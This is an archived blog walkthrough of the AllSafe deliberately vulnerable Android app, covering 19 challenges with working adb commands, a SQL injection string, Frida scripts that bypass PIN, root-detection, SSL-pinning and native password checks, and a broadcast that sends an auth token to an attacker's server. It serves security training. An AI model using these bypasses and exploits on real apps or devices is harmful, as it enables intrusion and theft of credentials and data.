# AllSafe Challenges

- **Source URL:** https://medium.com/@soliman_almansor/all-safe-challenges-599a09cce447?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20250123074203/https://medium.com/@soliman_almansor/all-safe-challenges-599a09cce447
- **Fetched:** 2026-12-24
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/7436 (id 7436)
- **Method:** wayback-machine-snapshot readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
# AllSafe Challenges

AllSafe Challenges Walkthrough

# 1. Insecure Logging

**Issue Description:**

insecure logging vulnerability happens when the application logs sensitive information, like username and password.

**Exploitation:**

`adb shell logcat --pid=<PID>`

# 2. Hardcoded Credentials

**Issue Description:**

Hardcoded credentials security issues occur when sensitive information, such as usernames, passwords, or API keys, is directly embedded into the source code of an application.

**there are two Hardcoded Credentials embedded in the application source code.**

one of them in the `strings.xml` file, it is `admin:password123`

the other one in the activity source code, it is `superadmin:supersecurepassword`

**Otherwards**

finding the Hardcoded Credentials manually is not a practical solution, so we need to automate the finding process.

there are many tools to use, but i will introduce two solutions:

# 3. Firebase Database

**Issue Description:**

**Firebase Realtime Database**: is a NoSQL-Based database, Stores data in a JSON format and syncs it across all clients in real-time, making it ideal for applications that need live updates, such as chat apps or collaborative tools.

if the database is misconfigured, typically due to insecure rules governing who can access the data. Firebase databases use security rules to control access, such as read and write permissions. If these rules are not properly configured, attackers can gain unauthorized access to the database.

For instance, If misconfigured with overly permissive rules like `"read": true` and `"write": true`, anyone with the URL can:

1. **Read sensitive data**: By accessing the `.json` endpoint, they can retrieve all stored data in JSON format.
2. **Write/modify data**: Attackers could add, delete, or alter the database content, leading to potential data loss or malicious exploitation.

Properly securing Firebase involves setting strict access rules based on authentication and user roles.

**Exploitation:**

first of all, we need to find the firebase database URI, many ways to achieve that, you can use the mentioned tool APK Leaks or you can find it manually by searching in the `strings.xml` file using keyword `firebase` :

the **exploitation** is very easy, just by querying `https://allsafe-8cef0.firebaseio.com/.json`, and if it was misconfigured, you will easily achieve **firebase database takeover.**

# 4. Insecure Shared Preferences

the `shared_prefs` directory is used to store **SharedPreferences**, which are key-value pairs of data. This directory contains XML files where the application can save small amounts of user-specific data.

It is commonly used for:

- Saving user settings (e.g., theme preferences, notification settings).
- Keeping app-specific preferences across sessions.

Each app has its own `shared_prefs` directory, typically located in the app's data directory on the device (`/data/data/<package_name>/shared_prefs/`)

**Issue Description:**

The `shared_prefs` directory in Android apps poses a security risk when sensitive data like authentication tokens, API keys, personally identifiable information (PII), or critical app configurations are stored in plain text. To prevent unauthorized access, it's important to encrypt such data or use secure storage mechanisms like the Android Keystore.

**Exploitation:**

check the `shared_prefs` directory:

it is containing the user credentials which considered as a security issue.

# 5. SQL Injection

This challenge is intended to take a user-supplied username and query its password without verifying the password.

**Issue Description:**

SQL injection (SQLi) is a web security vulnerability that allows an attacker to interfere with the queries a web application makes to its database. It happens when user inputs are not properly validated or sanitized, allowing malicious SQL code to be executed in the database. This can result in unauthorized data access, data manipulation, or even full control of the database.

SQL injection occurs because user inputs (like form fields or query parameters) are directly included in SQL queries without sufficient filtering, enabling attackers to insert malicious SQL statements.

**Exploitation:**

in the username field, type `anything' or 1=1 --`

# 6. PIN Bypass

anyways, the PIN code is already hardcoded in the activity source code and its `4863`

but, the challenge objective is to use a frida script either to hook the validation function and override its implementation to grant our access or to bruteforce the PIN code.

**Exploitation:**

**we have two approaches**

1. **hook the validation function to grant our access**

To achieve this, we need to spawn the application using a Frida script to make the `chkPin` function return `True` for any PIN provided.

```
Java.perform(function(){
var Pin_cls = Java.use("infosecadventures.allsafe.challenges.PinBypass");
Pin_cls.checkPin.implementation = function(x){
    return true;
    }
});
```
now we spawn the application using this script, by running

`frida -U -f infosecadventures.allsafe -l frida_scripts\approach#1.js`

now for any PIN you provide you will get `Access Granted, good job!` message.

2\. **bruteforce the PIN code**

the PIN consists of four digits, so we will need to make 10⁴=10000 attempts, so we will need to write a Frida script that automates this process

```
Java.perform(function() {
    var Pin_cls = Java.use("infosecadventures.allsafe.challenges.PinBypass");
    Pin_cls.checkPin.implementation = function(x) {
        for (var i = 0; i <= 9999; i++) {
            var isCorrectPin = this.checkPin(String(i).padStart(4, "0"));
            if (isCorrectPin) {
                console.log("\n[+] Correct PIN: " + i);
            }
        }
        return true;    
    }
});
```
now we spawn the application using this script, by running

`frida -U -f infosecadventures.allsafe -l frida_scripts\approach#2.js`

**Note:** the script will run but it will not log the Correct PIN value until a call made to the `chkPin` function, so we will need to input any random PIN to make a call to the function.

# 7. Root Detection

this challenge uses Rootbeer, to detect weather the device is rooted or not.

Rootbeer is popular because it is lightweight and simple to integrate into Android applications. The library performs a variety of checks to determine if a device is rooted, including:

1. **File System Checks**: Looks for files commonly associated with rooting, such as `su` binaries, `busybox`, and other root-related files in certain locations.
2. **Package Checks**: Searches for the installation of known root management apps like Magisk or SuperSU.
3. **Process Checks**: Scans for running processes related to root privileges or root access management tools.
4. **Command Execution**: Tries to run commands that typically require root access and checks the results to infer root status.

**Source Code Analysis**

the developer calls a function `isRooted` to check if the devices is rooted or not.

if the output of the function was `True`, then the application shows a message `Sorry, your device is rooted!` .

**Exploitation**

we do not have the trace the function, all we got to do is to hook the `isRooted` and Hijack its implementation to make it return `False`.

we can achieve this with a simple Frida script

```
Java.perform(function(){
var RootCls = Java.use("com.scottyab.rootbeer.RootBeer");
RootCls.isRooted.implementation = function(){
 return false;
 }
});
```
now, we need to spawn the application, using

`frida -U -f infosecadventures.allsafe -l frootbeer_bypass.js`

# 8. Secure Flag Bypass

In the context of Android applications, the **FLAG\_SECURE**

**Practical uses:**

- **Banking apps**: Protecting sensitive financial data.
- **Password managers**: Preventing leaks of stored passwords.
- **Healthcare apps**: Safeguarding personal health information.

**Exploitation**

many ways to bypass the Secure Flag, but i will introduce two

1. we can spawn the application using Frida with [flag\_secure bypass](https://gist.github.com/su-vikas/36410f67c9e0127961ae344010c4c0ef#file-screenshot-js), using `frida -U -f infosecadventures.allsafe -l flag_secure_bypass.js`
2. medusa has a module to bypass the Secure Flag

# 9. Deep Link Exploitation

**What is Deep Link?**

**deeplinks** are URLs that navigate users directly to a specific page or functionality within an app, bypassing the main or home screen. They allow users to access content or perform actions deep within the app, without needing to manually search for it.

**Example**: A deeplink `myapp://profile/1234` could open the profile page of the user with ID 1234 within an Android app.

**Issue Description**

Deep link exploitation occurs when an attacker manipulates these deep links to trigger unintended behavior or gain unauthorized access.

**Exploitation**

first of all, you will need to find the deep link in the application

**how to find the application’s deeplinks?**

go to the `AndroidManifist.xml` file and search for these keywords: `android:scheme` `android:host` `android:pathPrefix`

now, our deep link is `allsafe://infosecadventures/congrats`

as the activity defines an intent filter, so it is implicitly exported.

if you run `adb shell am start -a android.intent.action.VIEW "allsafe://infosecadventures/congrats"`

you will get a message tells you `no key provided!` , what key?!

so after analyzing the code, it calls the deep link with a query parameter called `key` stored in the `strings.xml` file, and embed it into the link.

**Exploitation:** `adb shell am start -a android.intent.action.VIEW "allsafe://infosecadventures/congrats?key=ebfb7ff0-b2f6-41c8-bef3-4fba17be410c"`

# 10. Insecure Broadcast Receiver

**What is a Broadcast Receiver?**

A **Broadcast Receiver** is a component in Android that listens for and responds to **system-wide or app-specific broadcast messages** (called “Intents”). These broadcasts can be sent by the system (e.g., notifying that the device battery is low or the device has booted) or by other applications.

there are two types of Broadcast receivers:

1. **Static Broadcast receivers:**

Example of a Static Broadcast Receiver:

```
<receiver android:name=".MyReceiver">
    <intent-filter>
        <action android:name="android.intent.action.BOOT_COMPLETED"/>
    </intent-filter>
</receiver>
```
- The approach of defining static broadcast receivers using the `<receiver>` tag in the `AndroidManifest.xml` was changed starting with Android 8.0 (API level / SDK 26).
- These receivers are always available to listen for the specified broadcast actions, even when the application is not running.

2\. **Dynamic Broadcast receivers:**

- Registered programmatically at runtime (e.g., in an `Activity` or `Service` using `registerReceiver()`).
- These receivers are only active while the app is running.

**Issue Description:**

The **Insecure Broadcast Receiver vulnerability** occurs when an app’s **Broadcast Receiver** component is improperly configured or insufficiently protected, allowing untrusted applications to send or intercept broadcasts, leading to unauthorized actions or information disclosure.

**What is an Insecure Broadcast Receiver Vulnerability?**

This vulnerability occurs when a Broadcast Receiver is not properly secured, making it possible for malicious apps to:

1. **Send malicious intents**: Trigger the Broadcast Receiver with crafted intents to perform actions or modify app behavior.
2. **Intercept sensitive data**: Capture broadcast messages meant for the app and gain access to sensitive information.
3. **Hijack application functionality**: Execute privileged functions by sending unauthorized or malformed intents, leading to potential privilege escalation or unintended behavior.

**Common Issues Leading to Insecure Broadcast Receivers**

1. **Exported Broadcast Receivers**: If a Broadcast Receiver is marked as `exported=true` in the manifest, it means that **any app on the device** can interact with it, including malicious apps. This allows attackers to send arbitrary broadcasts to the receiver.
2. **Lack of Permissions**: If the receiver does not enforce proper permission checks (such as requiring specific permissions to interact with it), unauthorized apps can send broadcasts without restriction.
3. **Improper Data Handling**: The Broadcast Receiver might process the data in the received intents without validation or sanitization, leading to potential attacks like **data injection** or **arbitrary code execution**.
4. **Implicit Broadcast Receivers**: If an app’s Broadcast Receiver is registered to listen to implicit intents, it might accept broadcasts from any source, which could result in malicious apps sending crafted intents to abuse the functionality.

**How to Find the Application’s Broadcast Receivers?**

- static broadcast receiver: by searching in the `AndroidManifist.xml` file, by using the keyword `receiver`once you could locate it, you can see what action handles this BroadcastReceiver.

- dynamic broadcast receiver: search for `registerReceiver()` in the android application’s code.

**Exploitation**

`adb shell am broadcast -a infosecadventures.allsafe.action.PROCESS_NOTE --es server "<ATTACKER'S_SERVER>" --es note 'Hello, World!' --es notification_message 'Hacked!' -n infosecadventures.allsafe/.challenges.NoteReceiver`

**Impact**

1. as the application requests the supplied server with the Hardcoded Authentication Token, so attacker can steal this Authentication Token
2. DoS

# 11. Vulnerable WebView

**WebView** is a component that allows to display web content within their applications. It essentially acts as a mini-browser, enabling apps to load and render web pages directly inside the app without needing to launch a separate browser.

**Issue Description**

WebViews in Android applications can pose security risks due to several potential misconfigurations or improper implementations. Here are the most common issues:

1. **JavaScript Enabled (Security Issue with** **setJavaScriptEnabled**
**)**

- If an app enables JavaScript (`setJavaScriptEnabled(true)`) without proper controls, it can expose the WebView to malicious scripts, increasing the risk of Cross-Site Scripting (XSS) attacks. Malicious scripts could access sensitive data or execute unwanted actions.

2\. **Exposing App Components to JavaScript (Bridging)**

- Android allows the app to expose Java methods to the WebView via the `addJavascriptInterface` method. If sensitive methods are exposed, an attacker could potentially exploit them to access sensitive information or perform privileged actions.

3\. **Unvalidated URLs in WebView**

- If a WebView is used to load URLs from untrusted or user-controlled sources without validation, an attacker could direct the WebView to malicious websites. This could lead to phishing attacks or the execution of malicious scripts.

4\. **File System Access (file:// URIs)**

- WebViews can be configured to access local resources, if the WebView uses `loadurl()`, using `file://` URIs. If improperly handled, attackers can exploit this to read files on the device, especially if combined with an XSS attack.

5\. **WebView Debugging Enabled in Production**

- WebView debugging can be useful during development but should be disabled in production apps (`setWebContentsDebuggingEnabled(false)`). If left enabled, it allows attackers to inspect and manipulate WebView content.

**Exploitation**

1. as the WebView has **setJavaScriptEnabled(true)**
 **,** so we can inject and execute arbitrary JavaScript code

**Exploitation:** `javascript:alert("XSS Detected!")`

2\. as the WebView uses the function **loadUrl()**`file://` schema

**Exploitation:** `file:///etc/hosts`

# 12. Certificate Pinning

**Exploitation**

we can use [**Universal Android SSL Pinning Bypass with Frida**](https://codeshare.frida.re/@pcipolloni/universal-android-ssl-pinning-bypass-with-frida/) from frida codeshare

spawn the application using

`frida -U -f infosecadventures.allsafe -l frida_scripts\universal-android-ssl-pinning-bypass-with-frida.js`

# 13. Weak Cryptography

**Exploitation**

we can use [**Intercept Android APK Crypto Operations**](https://codeshare.frida.re/@fadeevab/intercept-android-apk-crypto-operations/) from frida codeshare

spawn the application using

`frida -U -f infosecadventures.allsafe -l frida_scripts\Intercept_Android_APK_Crypto_Operations.js`

# 14. Insecure Service

when the **Start Audio Recorder Service****Read****Write****External Storage (SD Card)Record Audio .**

If these permissions are granted, the application starts a service called **RecorderService**`sdcard/Downloads/`).

so lets check the **RecorderService**

**Issue Description**

Since the service has **exported="true"**

**Exploitation**

`adb shell am startservice infosecadventures.allsafe/.challenges.RecorderService`

# 15. Object Serialization

The app creates a `User` object containing `username`, `password`, and `role`. This object is serialized using `ObjectOutputStream` and saved as `user.dat` in the external app storage, specifically in `/sdcard/Android/data/infosecadventures.allsafe/files/`. Serialization allows the object's state to be written to a file and later retrieved. Each `User` object has a `role` field. By default, it’s set to `"ROLE_AUTHOR"`. If the user’s role is `"ROLE_EDITOR"`, they are granted access to specific functionality; otherwise, access is denied.

**Exploitation**

The app do not implement cryptographic signing or hashing to verify the integrity of the serialized object before deserializing it.

The code is vulnerable to **insecure deserialization** because it blindly trusts the serialized `user.dat` file without verifying its integrity or authenticity.

An attacker can modify or tamper with the serialized file, changing the `role` field to `ROLE_EDITOR`, granting themselves higher permissions within the application.

so, we can easily download the application on our machine using `adb pull /sdcard/Android/data/infosecadventures.allsafe/files/user.dat C:\Users\moham\OneDrive\Desktop\user.dat`

then we can use any hex editor and edit our `ROLE` .

i will use [HxD](https://mh-nexus.de/en/downloads.php?product=HxD20)

then, delete the old file from `/sdcard/Android/data/infosecadventures.allsafe/files/` and push the new using `adb push C:\Users\moham\OneDrive\Desktop\user.dat /sdcard/Android/data/infosecadventures.allsafe/files/`

and now we have `ROLE_EDITOR` , implies that we could grant ourselves higher permissions.

# 16. Insecure Providers

the challenge says that we have two insecure content providers, the first one is a database provider, and the second one is a file provider.

**Exploitation**

C**ontent providers** are not invoked directly using **intents**. Instead, content providers are accessed via the **ContentResolver**

at first, we need to find these two providers, so lets check them in the AndroidMalifist.xml file.

the first one is the **database provider**, and it is exported, so we can call it directly and retrieve the database content using:

`adb shell content query --uri "content://infosecadventures.allsafe.dataprovider"`

the second one is the file provider, but it is not exported, so we can not read the file using:

`adb shell content read --uri "content://infosecadventures.allsafe.fileprovider"`

so, lets think about it…

The fact that the `FileProvider` has `grantUriPermissions="true"` means that **other components** (like exported activities) within the AllSafe app can interact with the provider using `Intent` and granted URIs. This is important because even though the `FileProvider` itself is not exported (as indicated by `android:exported="false"`), **other exported components** could still provide a pathway to interact with it.

**Issue Description**

the `android:grantUriPermissions="true"` allows other apps to temporarily access the content of the FileProvider via a URI, usually through the **FLAG\_GRANT\_READ\_URI\_PERMISSION****FLAG\_GRANT\_WRITE\_URI\_PERMISSION**

If there is an exported activity, service, or broadcast receiver in the AllSafe app that can accept `Intents` with URIs pointing to files managed by the `FileProvider`, then we might be able to abuse this mechanism to read or write files that should be restricted.

**Exploitation**

To exploit the `FileProvider` effectively, you need to figure out the **true path** of the files that are being shared via the URI. Android's `FileProvider` doesn’t expose the full file paths directly; instead, it uses URIs that map to files within certain predefined directories.

The `FileProvider` usually relies on a file named `provider_paths.xml`, located in the `res/xml` folder. This file defines the directories and file types that the `FileProvider` can expose.

Based on the content of the `provider_paths.xml`, the `<files-path>` element shows that the `FileProvider` is set up to expose files from the **app's internal storage** under the `files/` directory. Specifically, the `path="."` indicates that all files in the app's internal `files/` directory can potentially be accessed via the `FileProvider`.

**Path Breakdown:**

- The `files-path` refers to the app's internal storage at `/data/data/infosecadventures.allsafe/files/`.
- Since `path="."`, this allows access to **all files** in that directory.
- The `name="files"` is the identifier that will be used in the URI.

so, lets see what is the `/files/` in the directory:

so, the `readme.txt` is the only exposed file that we can read.

now our URI is:

`content://infosecadventures.allsafe.fileprovider/files/docs/readme.txt`

now, it is time to find **another components** (like exported activities) within the AllSafe app can interact with the provider using `Intent` and granted URIs.

after Investigations, i could figure out an exported activity that takes intent as extra called `ProxyActivity` ,

Since the activity is exported and doesn’t appear to validate the intent or the origin of the extra, **you may be able to exploit it to trigger arbitrary activities**, such as launching an activity with malicious intent. This means any intent that includes an extra called `"extra_intent"` can cause `ProxyActivity` to start another activity, with the content of the `"extra_intent"` potentially controlled by an attacker.

now, we can try leveraging this activity to start an intent that interacts with the `FileProvider` to read files. as there is an activity that reads from a URI passed in an intent, we can forward such an intent through `ProxyActivity` to trigger file access.

so, i programed a android app that do this for us, [link to PoC](https://github.com/solimanalmansor/AllSafe-Challenges-PoC/blob/main/InfoStealer.zip).

the file content: `LS0tLS0tLS0tLS0tLQpMRUFWRSBNRSBIRVJFCmV5SmhiR2NpT2lKSVV6STFOaUlzSW5SNWNDSTZJa3BYVkNKOS5leUp5YjJ4bElqb2lZV1J0YVc1cGMzUnlZWFJ2Y2lJc0ltNWhiV1VpT2lKbGJHeHBiM1F1WVd4a1pYSnpiMjRpTENKelpXTnlaWFFpT2lKWFpXeHNJR1J2Ym1VaElpd2lhV0YwSWpveE5qRTFOemt6TlRnM2ZRLlg4ZEV1WW93VDVPbXdDNElmLVptMHNidTRXaVdyLWtIclFqOURvVUU5VDgKLS0tLS0tLS0tLS0tLQ==`

By hardcoding the intent in the `ProxyActivity` instead of allowing a user-supplied intent as an extra, we mitigate the risk of malicious intent hijacking or unintended invocation of other activities. This approach prevents attackers from sending arbitrary intents that could potentially call unsafe activities or escalate privileges.

**Note**

same vulnerability was discovered in TikTok, [link to write-up](https://blog.oversecured.com/Oversecured-detects-dangerous-vulnerabilities-in-the-TikTok-Android-app/).

# 17. Arbitrary Code Execution

**Issue Description**

This class contains two security risks, specifically related to arbitrary code execution (RCE) vulnerabilities in both the `invokePlugins()` and `invokeUpdate()` methods.

**invokePlugins() Method** attempts to load and invoke a method from a dynamically loaded class from other installed apps without checking if it is a legitimate app or malicious app (specifically, any app with a package name starting with the application's package name).

Invoking a method from a dynamically loaded class from other installed apps is useful in specific scenarios where an Android application needs to enhance its functionality or integrate with other apps without directly bundling the code (such as **Third-Party Integration**, for example *\*\**A payment app might dynamically load code from a banking app to handle transactions or authentication, only if the banking app is installed.). However, this approach comes with significant security risks, especially if not properly handled.

This allows dynamically loading and executing code from potentially untrusted packages on the device.

**Exploitation**

An attacker could install a malicious app on the user’s device with a package name that starts with `infosecadventures.allsafe`. This malicious app could contain a class `infosecadventures.allsafe.plugin.Loader` with a method `loadPlugin` that runs malicious code when invoked. Since the app doesn't validate the origin of the code or the package's integrity, this could lead to Remote Code Execution (RCE).

so, i programed a android app that do this for us, [link to PoC](https://github.com/solimanalmansor/AllSafe-Challenges-PoC/blob/main/plugin.zip).

we will verify the ability to execute arbitrary code by touching a file on the data directory of the application called `RCE_discovered`

the developer should have done some checks at first, such checking if the application used was signed with the same developer keys as AllSafe application or verify the application’s signature.

# 18. Native Library

the challenge says that the secret is already hardcoded in the native library (`libnative_library.so`), so by reversing the application we can easily find the secret:

it is **supersecret .**

However, this is not the only approach to solving the challenge. As stated in the challenge description, we will utilize Frida to hook into the method within the library and bypass the password check.

**Exploitation**

from the Frida Ripple Shell, we can use some utilities:

→ `Process.enumerateModulesSync()` shows us all the native libraries loaded.

→ `Module.enumerateImportsSync("libnative_library.so")` enumerates us all the library exports

to attach the function `checkPassword` , we need to get to address of `checkPassword` function in the memory, so we can use: `Module.getExportByName("libnative_library.so","Java_infosecadventures_allsafe_challenges_NativeLibrary_checkPassword")`

so, this is the address `0xb70cf5b0` that our `checkPassword` loaded in the memory with

now, we store this address in a variable using:

→ `var addr = Module.getExportByName("libnative_library.so","Java_infosecadventures_allsafe_challenges_NativeLibrary_checkPassword")`

now, we are going to use `Interceptor` to hook the function and hijack its implementation to make it return true for any password supplied. [docs](https://frida.re/docs/javascript-api/#interceptor)

**Exploit: →** `Interceptor.attach(addr, {onEnter: function(args){}, onLeave: function(args){ args.replace(1)} });`

now, for any password we enter, we get the message `That’s it! Excellent work!`

we can spawn the application with this script, using:

`frida -U -l frida_scripts\checkPass_bypass.js -p <PID>`

```
// Locate the address of the native function in the library
var addr = Module.getExportByName("libnative_library.so", "Java_infosecadventures_allsafe_challenges_NativeLibrary_checkPassword");
// Hook into the function using Interceptor
Interceptor.attach(addr, {
    onEnter: function(args) {
        // This is where we can modify the input arguments if needed
        console.log("Function entered. Arguments:", args[0].toString());
    },
    onLeave: function(retval) {
        // Modify the return value of the function
        console.log("Original return value: " + retval.toInt32());
        
        // Changing the return value
        retval.replace(1); // Assuming you want to replace the return value with '1'
        
        console.log("New return value: " + retval.toInt32());
    }
});
```
# 19. Smali Patch

**What is Smali?**

**Smali** is the human-readable form of Dalvik bytecode used in Android apps. When Java code is compiled, it becomes a `classes.dex` file (Dalvik bytecode). Smali is the disassembled version of that `.dex` file, making it easier to read and modify for reverse engineering.

so, lets check the code…

the if condition here checks if the firewall is active, then shows you a message `Firewall is now activated, good job! 👍`

the code checks the output of the `equals` function weather it is `true` or `false` (`0` or `1`).

**Exploitation**

**what if we modified the Smali code to check if it is equal to 1 (true) instead of 0 (false)?**

i mean, what if we flipped the gate?, to check that the firewall is inactive instead of active.

in fact, this is a good idea, because if this happened, it would show us

`Firewall is now activated, good job! 👍` .

so, lets do this…

i will use a VS Code extension called [APKLab](https://github.com/APKLab/APKLab) to modify and patch the Smali code

At this point, lets observe the [Dalvik opcodes](http://pallergabor.uw.hu/androidblog/dalvik_opcodes.html) to see what the `if-eqz` function really does:

we can clearly see that it checks if the value of `vx` if equal to zero, then jumps to `cond_0` , to show you the message `Firewall is down, try harder!`

so, to invert the condition, i mean to make it check if the return value is **0 (false)**, we need to find the function that do this for us.

we will need to change the condition to `if-nez` instead of `if-eqz` , implies that we check if the value is **not equal to zero** instead of checking if it is **equal to zero**

now, we are ready to build and install the application.

At this point, if we check the code again, we can clearly see that the condition has been inverted, which implies that we have successfully made the code check whether the firewall is down, and it now shows us the message `Firewall is now activated, good job! 👍`

# Conclusion

I hope it provides valuable insights for strengthening your own security practices. If there are any questions or further clarifications needed, feel free to reach out.
